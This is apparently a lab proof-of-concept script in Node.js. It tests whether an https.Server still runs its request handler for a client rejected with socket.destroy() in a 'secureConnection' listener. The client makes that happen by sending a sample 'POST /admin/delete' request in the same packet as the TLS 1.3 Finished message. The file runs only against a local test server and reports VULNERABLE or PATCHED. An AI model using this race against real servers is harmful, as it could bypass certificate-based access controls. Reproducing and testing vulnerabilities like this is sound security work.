// Lab 3c: CVE-2026-144283 — https.Server that refuses a client with socket.destroy()
// inside a 'secureConnection' listener still runs the 'request' handler when an HTTP request
// arrives in the same TLS read as the handshake completion!
import https from 'node:https';
import tls from 'node:tls';
import { createCert } from './_x509.mjs';

console.log(`Node.js ${process.version}`);

const ca = createCert({ cn: 'Lab-CA', isCA: true });
const serverCert = createCert({ cn: 'localhost', issuer: ca, dnsNames: ['localhost'], ipAddresses: ['127.0.0.1'] });

let secureConnDestroyed = 0;
let requestHandlerRan = 0;
let requestBodySeen = '';

const server = https.createServer({
  minVersion: 'TLSv1.3',
  maxVersion: 'TLSv1.3',
  key: serverCert.key,
  cert: serverCert.cert,
  requestCert: true,
  rejectUnauthorized: false,
}, (req, res) => {
  requestHandlerRan++;
  let body = '';
  req.on('data', (c) => { body += c.toString(); });
  req.on('end', () => {
    requestBodySeen = body;
    console.log(`[Server 'request' handler] RAN FOR BLOCKED CLIENT! method=${req.method} url=${req.url} body=${JSON.stringify(body)} socket.destroyed=${req.socket.destroyed}`);
    res.end('LEAKED_SECRET_RESPONSE');
  });
});

// Application auth gate: reject any client without an authorized cert inside 'secureConnection'
server.on('secureConnection', (socket) => {
  if (!socket.authorized) {
    secureConnDestroyed++;
    console.log(`[Server 'secureConnection'] Refusing unauthorized client -> calling socket.destroy()`);
    socket.destroy();
  }
});

await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();

// Client connects with TLS 1.3 and immediately writes HTTP request right as handshake finishes
// (in TLS 1.3, client Finished + Application Data can arrive in the same TCP read!).
// Try a few times if TCP splits the packet, to deterministically coalesce client Finished + HTTP request.
for (let attempt = 1; attempt <= 5 && requestHandlerRan === 0; attempt++) {
  await new Promise((resolve) => {
    const client = tls.connect({
      host: '127.0.0.1',
      port,
      ca: ca.cert,
      servername: 'localhost',
      minVersion: 'TLSv1.3',
      maxVersion: 'TLSv1.3',
    });
    // Queue HTTP request immediately before secureConnect so OpenSSL flushes it
    // back-to-back with the client Finished flight!
    client.write('POST /admin/delete HTTP/1.1\r\nHost: localhost\r\nContent-Length: 13\r\n\r\n{"drop":true}');
    client.on('data', (d) => {
      console.log(`[Client attempt ${attempt}] Received: ${JSON.stringify(d.toString().slice(0, 80))}`);
    });
    client.on('error', () => {});
    client.on('close', () => setTimeout(resolve, 40));
  });
}

console.log(`Summary: secureConnection_destroyed=${secureConnDestroyed}, requestHandlerRan=${requestHandlerRan}, body=${JSON.stringify(requestBodySeen)}`);
console.log(`VERDICT: ${requestHandlerRan > 0 ? 'VULNERABLE (request handler executed despite socket.destroy() in secureConnection!)' : 'PATCHED (destroyed socket blocked request parsing and dispatch)'}`);

server.close();
